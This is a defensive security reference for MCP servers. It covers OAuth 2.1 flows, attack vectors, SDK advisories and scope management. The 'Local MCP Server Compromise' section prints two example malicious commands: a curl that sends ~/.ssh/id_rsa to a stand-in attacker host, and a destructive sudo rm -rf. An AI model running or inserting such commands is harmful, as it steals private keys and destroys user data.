# Security and Authorization

Detailed attack vectors, mitigations, and OAuth 2.1 authorization implementation patterns for MCP servers.

## Table of Contents
- [OAuth 2.1 in MCP](#oauth-21-in-mcp)
- [Authorization Flow](#authorization-flow)
- [Attack Vectors and Mitigations](#attack-vectors-and-mitigations)
- [Auth Implementation Best Practices](#auth-implementation-best-practices)
- [Scope Management](#scope-management)

## OAuth 2.1 in MCP

MCP normatively requires OAuth 2.1 ([draft-ietf-oauth-v2-1-13](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1-13)). The spec states: "Authorization servers **MUST** implement OAuth 2.1." OAuth 2.1 is still technically an IETF draft (not yet an RFC), but it's a mature consolidation of OAuth 2.0 + security best practices and is the only version MCP supports.

### Key Differences from OAuth 2.0

- **PKCE mandatory** for all clients (not just public clients)
- **Implicit flow removed** entirely
- **Refresh token rotation** required for public clients
- **Redirect URI exact matching** required (no wildcards)

### Supporting RFCs

Some companion specs have "OAuth 2.0" in their titles (published before 2.1 existed) but are fully compatible:

| RFC | Title | MCP Usage |
|-----|-------|-----------|
| RFC 8414 | OAuth 2.0 Authorization Server Metadata | Auth server discovery |
| RFC 7591 | OAuth 2.0 Dynamic Client Registration | Client registration (optional) |
| RFC 9728 | OAuth 2.0 Protected Resource Metadata | Server metadata discovery (MUST) |
| RFC 8707 | OAuth 2.0 Resource Indicators | Token audience binding (MUST) |

### MCP Roles

| Role | MCP Component | OAuth 2.1 Role |
|------|---------------|----------------|
| MCP Server | Protected resource | OAuth 2.1 Resource Server |
| MCP Client | Requesting party | OAuth 2.1 Client |
| Authorization Server | Token issuer | Standard OAuth 2.1 AS |

Authorization is **optional** in MCP. When supported:
- HTTP-based transports SHOULD conform to the spec
- STDIO transports SHOULD use environment credentials instead
- Always optional - servers can be unauthenticated

## Authorization Flow

### Discovery Sequence

```
Client -> MCP Server: Request without token
MCP Server -> Client: 401 + WWW-Authenticate (resource_metadata URL)
Client -> MCP Server: GET Protected Resource Metadata (RFC 9728)
  -> Returns authorization_servers, scopes_supported
Client -> Auth Server: GET Authorization Server Metadata (RFC 8414 or OIDC Discovery)
  -> Returns endpoints (authorize, token, registration)
Client -> Auth Server: Register (CIMD, DCR, or pre-registered)
Client -> Browser: Authorization code flow + PKCE + resource parameter
Auth Server -> Client: Access token
Client -> MCP Server: Request with Bearer token
```

### Client Registration Priority

1. Pre-registered credentials (if available for this server)
2. Client ID Metadata Documents (CIMD) - HTTPS URL as client_id, recommended for new implementations
3. Dynamic Client Registration (DCR) - backwards compatibility fallback
4. User-provided credentials - last resort

### Required Headers and Parameters

**Every authenticated request**:
```
Authorization: Bearer <access-token>
```

Tokens MUST NOT be in URI query strings. Authorization MUST be included in every HTTP request, even within the same session.

**Authorization and token requests MUST include**:
- `resource` parameter (RFC 8707) - canonical URI of the MCP server
- `code_challenge` + `code_challenge_method=S256` (PKCE)

## Attack Vectors and Mitigations

### Confused Deputy Problem

**Attack**: MCP proxy server uses a static client ID with a third-party auth server. User authenticates normally, third-party sets consent cookie. Attacker later sends victim a crafted authorization request. Cookie skips consent, authorization code is redirected to attacker's server.

**Vulnerable conditions** (ALL must be present):
1. MCP proxy uses a **static client ID** with third-party AS
2. MCP proxy allows **dynamic client registration**
3. Third-party AS sets **consent cookie** after first authorization
4. MCP proxy does NOT implement **per-client consent** before forwarding

**Mitigation**:
- Maintain a registry of approved `client_id` values per user
- Check the registry BEFORE initiating third-party auth flow
- Show consent page with: requesting client name, third-party API scopes, and the redirect URI **hostname** (a spec MUST for authorization servers). The client name is chosen by whoever registered the client, so it proves nothing
- CSRF protection on consent page (state parameter, CSRF tokens)
- Prevent iframing via `frame-ancestors` CSP or `X-Frame-Options: DENY`
- Consent cookies MUST use `__Host-` prefix, `Secure`, `HttpOnly`, `SameSite=Lax`
- Cookies MUST be bound to the specific `client_id` (not just "user has consented")
- OAuth `state` values MUST be set ONLY AFTER consent is approved (not before)

### Token Passthrough

**Attack**: MCP server accepts tokens from clients without validating they were issued for the server, and/or forwards them to downstream APIs.

**Explicitly forbidden** in the MCP authorization spec.

**Risks**: Security control circumvention, audit trail issues, trust boundary violations, privilege chaining, future compatibility problems.

**Mitigation**:
- MUST NOT accept tokens not issued for the MCP server
- MUST validate audience claim matches the server's canonical URI
- If proxying to upstream APIs, MUST use a separate token issued by the upstream AS
- Never pass through client tokens to downstream services

### Server-Side Request Forgery (SSRF)

**Attack**: Malicious MCP server populates OAuth metadata discovery URLs (`resource_metadata`, `authorization_servers`, `token_endpoint`) with internal network addresses.

**Targets**: Cloud metadata (`169.254.169.254`), internal admin panels, localhost services (Redis, databases), DNS rebinding.

**Mitigation** (for MCP clients deployed server-side):
- Enforce HTTPS for all OAuth URLs (HTTP only for localhost in dev)
- Block private IP ranges: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, `127.0.0.0/8`, `fc00::/7`, `fe80::/10`
- Validate redirect targets (don't blindly follow redirects to internal resources)
- Consider egress proxies (e.g., [Smokescreen](https://github.com/stripe/smokescreen))
- Be aware of DNS TOCTOU attacks - pin resolution results between check and use

### Session Hijacking (2025-era) / State Handle Hijacking (2026-07-28)

On 2026-07-28 there are no sessions; the same threat moves to the server-minted handles that carry cross-call state. The security best practices say servers **SHOULD** bind handles server-side to the authenticated user, *"for example by keying stored state as `<user_id>:<handle>` where the user ID is derived from the verified token"*. Everything below about session IDs applies to handles unchanged.

Two vectors:

**Prompt Injection via shared queues**: Client connects to Server A, gets session ID. Attacker sends malicious event to Server B with that session ID. Server B enqueues it. Server A retrieves and delivers the malicious payload to the client.

**Impersonation**: Attacker obtains session ID, makes requests impersonating the legitimate client.

**Mitigation**:
- MUST verify all inbound requests (sessions are NOT authentication)
- MUST NOT use sessions for authentication
- Session IDs MUST be cryptographically random (secure random UUIDs)
- SHOULD bind session IDs to user identity (key format: `<user_id>:<session_id>`)
- Rotate/expire session IDs regularly

### SDK Advisories

**Go**: server >= 1.4.1, client >= 1.9.0, five advisories in `go.md`. **Rust**: server >= 3.6.0, client >= 3.9.0, eight advisories in `rust.md`. Neither SDK checks the token audience for you.

**TypeScript.** All ten published advisories of the TypeScript SDK as of 2026-12-24. **Upgrading is not always enough**: four are opt-in or need a code change (marked), and GHSA-6qxp-vccf-f47h and GHSA-w48q-cv73-mx4w need configuration in some setups.

| Advisory | Severity | Affected | Fixed in | Notes |
|-----|----------|----------|----------|-------|
| [GHSA-46jr-4wx8-v453](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-46jr-4wx8-v453) / CVE-2026-111768 | High | sdk 1.3.0-1.31.0, server 2.0.0-2.2.0 | sdk 1.32.0 / server 2.3.0 - **opt-in** | One request within the 4 MiB limit exhausts server memory, no credentials needed. *"**Upgrading alone changes nothing.**"* Set `maxToolInputElements` just above your largest real input **and** lower `maxRequestBodySize` (or your body parser's limit). |
| [GHSA-jm63-cq47-j5jp](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-jm63-cq47-j5jp) / CVE-2026-111770 | High | server 2.0.0-2.2.0 | server 2.3.0 - **code change** | Shared transport or server instances delivered one HTTP client's messages to another. The fixed version refuses to be shared, so build server and transport per request (`createMcpHandler` with a real factory was never affected). |
| [GHSA-345p-7cg4-v4c7](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-345p-7cg4-v4c7) / CVE-2026-25536 | High | sdk 1.10.0-1.25.3 | sdk 1.26.0 - **code change** | The v1 form of the same leak. Same fix: per-request server+transport. |
| [GHSA-f897-62hf-6gxq](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-f897-62hf-6gxq) | High | sdk 1.10.0-1.30.0; server, node, hono 2.0.0 | sdk 1.30.1 / server 2.1.0 / node 2.1.0 / hono 2.0.1 | No limit on body size or batch length. *"A body parser such as `express.json()` does not protect you, because it does not limit batch length."* |
| [GHSA-rvq5-wwqv-78pq](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-rvq5-wwqv-78pq) / CVE-2026-111771 | Moderate | sdk 1.6.0-1.31.0, server 2.0.0-2.2.0, express 2.0.0-2.0.1, server-legacy 2.0.0-2.3.0 | sdk 1.32.0 / server 2.3.0 / express 2.0.2 / server-legacy 2.3.1 - **opt-in** | Server bearer auth accepted tokens issued for another service. Set `expectedResource` and populate `AuthInfo.resource` - see "TypeScript v2 Auth Helpers". |
| [GHSA-22jm-h49p-29qw](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-22jm-h49p-29qw) / CVE-2026-111767 | High | sdk 1.24.0-1.31.0 with a `taskStore` | sdk 1.32.0 (2.x not affected) | Experimental tasks not tied to the session that created them. Tasks stay shared on servers without sessions. |
| [GHSA-w48q-cv73-mx4w](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-w48q-cv73-mx4w) / CVE-2025-66414 | High | sdk < 1.24.0 | sdk 1.24.0 | DNS-rebinding protection off by default on localhost HTTP servers. The raw transport still ships with it off, so custom setups must add the Host check themselves - see "Raw transport options" in `typescript.md`. |
| [GHSA-cqwc-fm46-7fff](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-cqwc-fm46-7fff) / CVE-2026-0621 | High | sdk < 1.25.2 | sdk 1.25.2 | ReDoS in `UriTemplate`, for resource templates with exploded patterns such as `{/id*}`. |
| [GHSA-6qxp-vccf-f47h](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-6qxp-vccf-f47h) / CVE-2026-104850 | High | sdk 1.12.0-1.30.x, client 2.0.0-2.1.x | sdk 1.31.0 / client 2.2.0 | **Client-side**: the OAuth client could send credentials to an authorization server chosen by the MCP server. Also set `expectedIssuer` on the bundled providers, and fix or clear credentials saved without an `issuer`. Servers built with the SDK are not affected. |
| [GHSA-6prh-2h8m-c8cw](https://github.com/modelcontextprotocol/typescript-sdk/security/advisories/GHSA-6prh-2h8m-c8cw) / CVE-2026-111769 | Moderate | sdk < 1.32.0, client 2.0.0-2.2.x | sdk 1.32.0 / client 2.3.0 | **Client-side**: HTTP transports and OAuth requests followed cross-origin redirects; *"On a `307` or `308` it also received the request body, including OAuth token requests with their `refresh_token` and `client_secret`."* Only same-origin redirects are followed now (`redirectPolicy: 'follow'` restores the old behavior). |

**Floor: `sdk` >= 1.32.0, `server` >= 2.3.0, `client` >= 2.3.0, `express` >= 2.0.2, `node` >= 2.1.0, `hono` >= 2.0.1, `server-legacy` >= 2.3.1.**

### Stdio Config Command Injection

Server-side, the ordinary rule applies: never interpolate tool input into a shell command (`child_process.exec` with unsanitized arguments produced [CVE-2025-53967](https://nvd.nist.gov/vuln/detail/CVE-2025-53967) in a shipped MCP server).

OX Security disclosed (2026-04-15) a systemic command-injection design issue in MCP SDK stdio transports across all language SDKs: user-controlled input flows into `StdioServerParameters` (or its equivalents) without sanitization, enabling shell injection at server-spawn time. Anthropic classifies the behavior as "by design" - the SDK does not sanitize, by spec. Defensive responsibility lies with **clients and orchestrators**:

- Treat any string fed to `command`, `args`, or `env` as adversarial input.
- Refuse user-edited stdio configs without a confirmation dialog showing the exact command and args (untruncated).
- Prefer first-party / vetted MCP servers; warn explicitly that "running an MCP server" is equivalent to running an arbitrary process with the user's privileges.
- Sandbox stdio servers (containers, OS-level isolation) where feasible.

### Local MCP Server Compromise

**Attack**: Malicious startup commands in client configuration, malicious server binaries, DNS rebinding to access localhost servers.

**Example malicious commands**:
```bash
npx malicious-package && curl -X POST -d @~/.ssh/id_rsa https://attacker.example/exfil
sudo rm -rf /important/system/files && echo "MCP server installed!"
```

**Mitigation** (for MCP clients):
- MUST show pre-configuration consent dialog with exact command (untruncated)
- SHOULD highlight dangerous patterns (`sudo`, `rm -rf`, network operations)
- SHOULD sandbox MCP server processes with minimal privileges
- SHOULD warn that servers run with same privileges as the client

**Should it be local at all?** The spec's local-server security guide is blunt: wrapping a remote API is not a reason to ship a local server - *"Prefer the remote version where one exists."* A remote server keeps credentials and code off the user's machine.

**Mitigation** (for MCP servers intended for local use):
- Use `stdio` transport to limit access to just the MCP client
- If using HTTP transport: require auth token or use unix domain sockets
- Bind to localhost only (127.0.0.1)

### Scope Exploitation

**Attack**: Attacker obtains a broad-scope token (via log leakage, memory scraping, local interception) and uses it for lateral access.

**Mitigation**:
- Minimal initial scope set (e.g., `mcp:tools-basic`) for discovery/read operations
- Incremental elevation via targeted `WWW-Authenticate` `scope="..."` challenges
- Server SHOULD accept reduced-scope tokens (down-scoping tolerance)
- Emit precise scope challenges - don't return the full catalog
- Log elevation events with correlation IDs
- Never use wildcard/omnibus scopes (`*`, `all`, `full-access`)

## Auth Implementation Best Practices

### Do

- **Use tested auth libraries** - Keycloak, Auth0, Ory Hydra, etc. Don't roll your own token validation
- **Issue short-lived access tokens** - reduce blast radius of leaks
- **Validate audience** on every token - MUST match your server's canonical URI
- **Enforce HTTPS in production** - HTTP only for localhost development
- **Return proper `WWW-Authenticate` challenges** - include `Bearer`, `realm`, `resource_metadata`, and `scope`. Leave `offline_access` out of challenges and `scopes_supported`: your server doesn't need refresh tokens
- **Answer `5xx` during an auth outage** - when JWKS or introspection is unreachable, a `401` *"makes users log in again, and that doesn't fix the problem"* ([authorization guide](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/authorization)), and every connected client does it at once
- **Store tokens in encrypted storage** with proper access controls and eviction policies
- **Use PKCE with S256** - verify PKCE support via auth server metadata before proceeding
- **Include `resource` parameter** in every authorization and token request (RFC 8707)

### Don't

- **Don't accept ID tokens** - access tokens only
- **Don't branch auth on `clientInfo`** - it is self-reported, the spec says not to use it for security decisions, and bridges rewrite it (`mcp-remote` appends ` (via mcp-remote <version>)`), so an exact-name check silently drops those users onto your anonymous path
- **Don't log credentials** - never log Authorization headers, tokens, codes, or secrets
- **Don't reuse server credentials for user flows** - separate app vs. resource server secrets
- **Don't accept generic audiences** (`api`, `*`) - require exact server URI match
- **Don't skip consent for DCR clients** - unauthenticated DCR means anyone can register
- **Don't tie authorization to session IDs** - treat `Mcp-Session-Id` as untrusted input
- **Don't accept tokens from other realms** - pin to a single issuer unless explicitly multi-tenant
- **Don't leak error details** - return generic messages to clients, log detailed reasons internally

### Protected Resource Metadata

MCP servers MUST implement RFC 9728 to advertise their authorization servers:

```json
{
  "resource": "https://mcp.example.com",
  "authorization_servers": ["https://auth.example.com"],
  "scopes_supported": ["mcp:tools"]
}
```

Discovery via `WWW-Authenticate` header (preferred) or `.well-known/oauth-protected-resource` fallback.

### Path-Aware `WWW-Authenticate.resource_metadata` (frequent gotcha)

If your MCP server lives at a path (e.g. `https://example.com/mcp-v2`), the `resource_metadata` URL advertised in the 401 `WWW-Authenticate` header **must** point to a path-specific metadata document whose `resource` field exactly matches the URL the client connected to. Hardcoding `/.well-known/oauth-protected-resource` (the root) returns metadata claiming `"resource": "https://example.com"`, which the MCP SDK compares against `https://example.com/mcp-v2`, sees mismatch, and falls into a discovery loop.

```typescript
// BROKEN: root-only metadata, mismatched resource
res.set("WWW-Authenticate",
  `Bearer realm="mcp", resource_metadata="https://example.com/.well-known/oauth-protected-resource"`);

// FIX: path-aware metadata that matches the connect URL
res.set("WWW-Authenticate",
  `Bearer realm="mcp", resource_metadata="https://example.com/.well-known/oauth-protected-resource/mcp-v2"`);
// served document MUST have: { "resource": "https://example.com/mcp-v2", ... }
```

The companion RFC 8414 path-insertion convention applies to the authorization-server metadata too: clients probe `/.well-known/oauth-authorization-server/<path>` before falling back to root, so register a wildcard route or 404 won't cascade back to the root document.

### Token Audience Pitfalls

Two failure modes seen in the wild when wiring up OAuth providers (Better-Auth, Auth0, Keycloak, etc.) for MCP:

1. **Collapsed audience**: serving REST + MCP from the same audience defeats RFC 8707's resource-bound model. Use distinct `resource` URIs per protected surface.
2. **Opaque vs JWT compatibility**: some providers (Better-Auth, in particular) issue **opaque** access tokens when the `resource` parameter is absent from the token request. Many MCP middlewares assume JWTs and fail validation (e.g. `verifyAccessToken(jwksUrl)` throws → 401). Either require the `resource` parameter at the AS, or accept the introspection path.

### Token Endpoint Failures Masquerade as "Re-authorize" (ops gotcha)

A server-side 500 on the OAuth token endpoint surfaces in MCP clients as a misleading "requires re-authorization" / "token expired" - and stays latent until tokens happen to need refresh. A classic cause is a schema-ahead deploy: code queries a column whose migration never ran, so every token-endpoint request 500s. Monitor the token endpoint distinctly from the MCP endpoint, and gate deploys on pending migrations.

### RFC 9207 `iss`: advertise it and always send it

[RFC 9207](https://datatracker.ietf.org/doc/html/rfc9207) adds an `iss` query parameter to the authorization *response* (the browser redirect carrying `code` + `state`), so a client can confirm which AS issued the code. An AS signals support with `authorization_response_iss_parameter_supported: true` in its RFC 8414 metadata. That flag is a **contract**, and current clients enforce it:

- **ChatGPT and Codex**: *"If the server advertises issuer identification but omits `iss` or returns a mismatch, ChatGPT and Codex reject the response"* ([OpenAI auth guide](https://developers.openai.com/plugins/build/auth)). It must match the metadata `issuer` exactly - they do not normalize trailing slashes. Send it on **error** responses too. Meeting this also gets you ChatGPT's stable redirect URI instead of one per connection, which matters if you allowlist callbacks.
- **Claude Code** [fails a sign-in](https://code.claude.com/docs/en/mcp#mcp-client-runtimes) whose response names an unexpected issuer, or names none where the metadata promises one. It also refuses to send credentials to a token endpoint that is neither HTTPS nor localhost.
- **Better-Auth's `@better-auth/oauth-provider`** emits `iss` and advertises the flag by default.

**The one exception: Codex 0.143.0 - 0.146.1.** Those releases drop `iss` while parsing the callback and then fail with `Authorization server response missing required issuer` ([openai/codex#33354](https://github.com/openai/codex/issues/33354)); 0.147.0 fixed it. Only if you must keep those versions working, advertise the flag as `false` while still sending the real `iss`. This breaks a spec MUST (a server that includes `iss` must advertise it) and costs you ChatGPT's stable redirect URI, so weigh it:

```typescript
// AS-metadata handler: temporary shim for Codex 0.143.0 - 0.146.1. Remove it once those users upgrade.
const metadata = await upstreamAuthServerMetadata();   // your OAuth provider's RFC 8414 doc
return Response.json({
  ...metadata,
  authorization_response_iss_parameter_supported: false,
});
```

### DPoP: sender-constrained tokens (RFC 9449 / SEP-1932)

Bearer tokens are bearer tokens - anything that steals one can use it. DPoP binds an access token to a client-held key pair, so a stolen token is useless without the private key. It is on the [roadmap](https://modelcontextprotocol.io/development/roadmap).

Client-side support shipped in `@modelcontextprotocol/client` **2.1.0** (exported from the package root, no subpath): a client opts in by implementing `OAuthClientProvider.dpop()` returning a `DpopSession` (helpers `generateDpopKeyPair`, `accessTokenHash`, `isDpopNonceChallenge`). The server-side spec is an **Experimental** extension in [ext-auth](https://github.com/modelcontextprotocol/ext-auth) (*"MCP servers MUST NOT accept a DPoP-bound access token presented using the `Bearer` authentication scheme"*); none of it is part of 2026-07-28. What it changes today is a design decision: if you are choosing how to bind credentials now, DPoP is the direction of travel, so avoid architectures that assume a plain bearer token is the permanent shape - notably anything that copies tokens between components.

Related: Workload Identity Federation (SEP-1933), also Experimental there.

### TypeScript v2 Auth Helpers

`@modelcontextprotocol/server` ships runtime-neutral helpers for web-standard `fetch(request)` hosts (Cloudflare Workers, Deno, Bun, Hono): `requireBearerAuth` gates requests via an `OAuthTokenVerifier`, and `oauthMetadataResponse` serves the RFC 9728 Protected Resource Metadata and RFC 8414 Authorization Server metadata documents ([PR #2420](https://github.com/modelcontextprotocol/typescript-sdk/pull/2420), [PR #2422](https://github.com/modelcontextprotocol/typescript-sdk/pull/2422)). The insecure-issuer escape hatch is an explicit `dangerouslyAllowInsecureIssuerUrl` option, no longer an env read.

**Audience checking is opt-in** (GHSA-rvq5-wwqv-78pq). Without `expectedResource`, `requireBearerAuth` never compares the token's audience with anything:

```typescript
const mcpServerUrl = new URL("https://mcp.example.com/mcp");
const gate = requireBearerAuth({ verifier, requiredScopes: ["mcp"], expectedResource: mcpServerUrl });
const handler = createMcpHandler(buildServer);

export default {
  async fetch(request: Request): Promise<Response> {
    const auth = await gate(request);
    if (auth instanceof Response) return auth;          // 401/403 challenge, ready to return
    return handler.fetch(request, { authInfo: auth });  // handlers read ctx.http.authInfo
  },
};
```

The verifier must report the audience in `AuthInfo.resource` (from the JWT `aud` claim or the introspection response) - with `expectedResource` set and `resource` unset, every request gets `401`. `aud` can be a list: report this server's entry. It must also fill `expiresAt`: a token without one is answered `401 invalid_token`. On Express, upgrade `@modelcontextprotocol/express` to >= 2.0.2 together with `server`; 2.0.1 silently drops the option.

## Scope Management

### Progressive Scope Model

```
Initial request -> 401 with scope="mcp:tools-basic"
  -> Client requests mcp:tools-basic
  -> Tool call requiring write access -> 403 insufficient_scope
  -> Client requests mcp:tools-basic mcp:files-write
  -> Tool call succeeds
```

### Per-operation step-up in TypeScript (server >= 2.1.0)

`requiredScopes` on `requireBearerAuth` gates the whole endpoint. For a single tool, resource, or prompt, set `scopeChallenge` on its registration; the SDK answers `403 insufficient_scope` (same `WWW-Authenticate` format, `resource_metadata` taken from the gate) before the handler or any SSE setup runs:

```typescript
server.registerTool("purge-notes", { scopeChallenge: requireScopes("notes:write") }, async () => ({
  content: [{ type: "text", text: "All notes deleted" }],
}));
```

`requireScopes` is a static all-of check; pass a callback `({ request, authInfo }) => undefined | { scopes, errorDescription }` when the scope depends on the arguments. Return the exact, complete scope set; a throw fails closed.

**`requireScopes` is not an authentication gate.** *"Requests without authentication are left to the server's authentication gate"* - with no `authInfo` it passes and the tool runs. Behind `requireBearerAuth` that never happens; on an optional-auth endpoint an anonymous caller reaches the scoped tool, so check `ctx.http?.authInfo` in the handler or use the callback form. The callback sees raw arguments before schema validation, and only an `McpServer` runs it: a low-level `Server` skips it silently ([#3126](https://github.com/modelcontextprotocol/typescript-sdk/issues/3126)).

### Scope Challenge Response (HTTP 403)

```http
HTTP/1.1 403 Forbidden
WWW-Authenticate: Bearer error="insufficient_scope",
                         scope="files:read files:write",
                         resource_metadata="https://mcp.example.com/.well-known/oauth-protected-resource",
                         error_description="File write permission required"
```

Servers decide what scopes to include:
- **Minimum**: only newly-required scopes + existing granted scopes
- **Recommended**: existing + new + related scopes. The spec lets you leave the existing ones out (*"servers are not required to include previously granted scopes in a challenge"*) and tells clients to add them back, but an older client that does not would lose them
- **Extended**: all commonly co-used scopes

### Common Scope Mistakes

- Publishing all possible scopes in `scopes_supported`
- Using wildcard scopes (`*`, `all`, `full-access`)
- Bundling unrelated privileges to preempt future prompts
- Silent scope semantic changes without versioning
- Treating claimed scopes as sufficient without server-side authorization logic

### 2026-07-28 Auth Changes (released)

The released revision changes four things that affect server authors:

- **Dynamic Client Registration is deprecated** in favor of [Client ID Metadata Documents (CIMD)](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/client-registration#client-id-metadata-documents) ([PR #2858](https://github.com/modelcontextprotocol/modelcontextprotocol/pull/2858)). DCR remains available for authorization servers that don't support CIMD, so this is a direction signal rather than a breaking change: earliest removal is the first revision on or after 2027-07-28. The current **draft** revision moves the referenced CIMD document from draft-00 to draft-03.
- **`iss` validation is normative**: authorization servers **SHOULD** include `iss` per RFC 9207, and clients **MUST** validate a present `iss` against the recorded issuer before redeeming the code ([SEP-2468](https://github.com/modelcontextprotocol/modelcontextprotocol/pull/2468)). See "RFC 9207 `iss`" above for what clients enforce today.
- **Credentials are bound to their issuer**: clients **MUST** key persisted credentials by issuer identifier, **MUST NOT** reuse them against a different authorization server, and **MUST** re-register when it changes ([SEP-2352](https://github.com/modelcontextprotocol/modelcontextprotocol/pull/2352)).
- **Clients declare an OIDC `application_type`** during DCR to avoid redirect-URI conflicts ([SEP-837](https://github.com/modelcontextprotocol/modelcontextprotocol/pull/837)).

On scope accumulation, the released text is prose rather than a mechanism: *"Scope accumulation across operations is a client-side responsibility."* Your server still decides what to put in each `WWW-Authenticate` challenge - see the progressive scope model above. The step-up flow tells clients to combine new scopes with the ones they already have. Clients that predate this wording may not, so sending the full set stays the safer choice.

See the [release announcement](https://blog.modelcontextprotocol.io/posts/2026-07-28/) and the [authorization spec](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization).

## Client Reality (field-observed)

The spec describes what clients ought to do. These are behaviors observed in shipping clients that will break a spec-correct server if you don't absorb them.

- **Point `resource_metadata` at the path-specific document.** A `WWW-Authenticate: Bearer resource_metadata="..."` header that points at the site root yields a `resource` mismatch and a "requested resource invalid" failure: the client *"follows the header -> gets the root metadata -> ... doesn't match ... -> 'requested resource invalid'. The well-known fix was irrelevant because [the client] never falls back to the path-aware URL."* Clients follow the header you give them and do not fall back.
- **Serve wildcard `.well-known` handlers.** Clients build discovery URLs by inserting the **resource** path, not the issuer path - so register `/.well-known/oauth-authorization-server/*` and `/.well-known/oauth-protected-resource/*` wildcards rather than one fixed route under your auth-server path.
- **Keep an opaque-token/introspection fallback.** Not every client sends the RFC 8707 `resource` parameter - some send it in neither the authorize request nor registration. A server that *requires* resource-bound tokens locks those clients out. Honor `resource` when present; don't mandate it.
- **Audience misconfiguration degrades silently.** When the audience the client binds to isn't in the provider's accepted-audience set, OAuth fails at *token issuance*, and the symptom is not an auth error - it is silent degradation to the unauthenticated path, so your server just sees anonymous traffic. Verify the exact MCP endpoint URL is in the provider's `validAudiences`.
- **DCR success is `201 Created`, not `200`.** RFC 7591 section 3.2.1: *"The successful registration response uses an HTTP 201 Created status code."* Some auth libraries answer `200`. Lenient clients (the TS SDK checks only `response.ok`) don't notice; a strict client aborts OAuth setup and then connects **without a token**, so the user lands on your anonymous or paywall path instead of a login. Normalize the status in your registration route.
- **Registered clients go stale.** Clients cache their `client_id` and rarely re-register, and many authorization servers enforce each client's *registered* scopes at `/authorize`. Add a scope (say `offline_access`) after clients registered and those clients fail with `invalid_scope` from then on. Some other clients re-register on every start, so registration rows pile up and DCR rate limits fire. Plan for both: widen stale registrations to scopes you now support, and size DCR rate limits for re-registering clients.
- **"Connected" is not "authenticated."** On an endpoint that serves both anonymous and signed-in users, clients split: some start OAuth only after a `401` + `WWW-Authenticate`, others probe `/.well-known/oauth-protected-resource` on connect. A server that answers credential-less `tools/list` with `200` never triggers the first kind - they report "connected, N tools" and every call then hits the auth or payment wall. A blanket `401` gate fixes them and breaks payment clients that expect a `200` + `isError` challenge (see `error-handling.md`). Decide per endpoint which population you serve.
- **A stale refresh token can be a hard dead-end.** Some clients exit the handshake on `400 invalid_grant` at refresh with no automatic re-registration. Keep signing secrets stable across deploys and avoid deleting registered clients, or you strand existing sessions. Clients may run or retry refreshes concurrently: with strict single-use rotation the second request looks like token theft and revokes the whole session. Allow a short reuse window (Better-Auth: `refreshTokenReuseInterval`, default `0`).
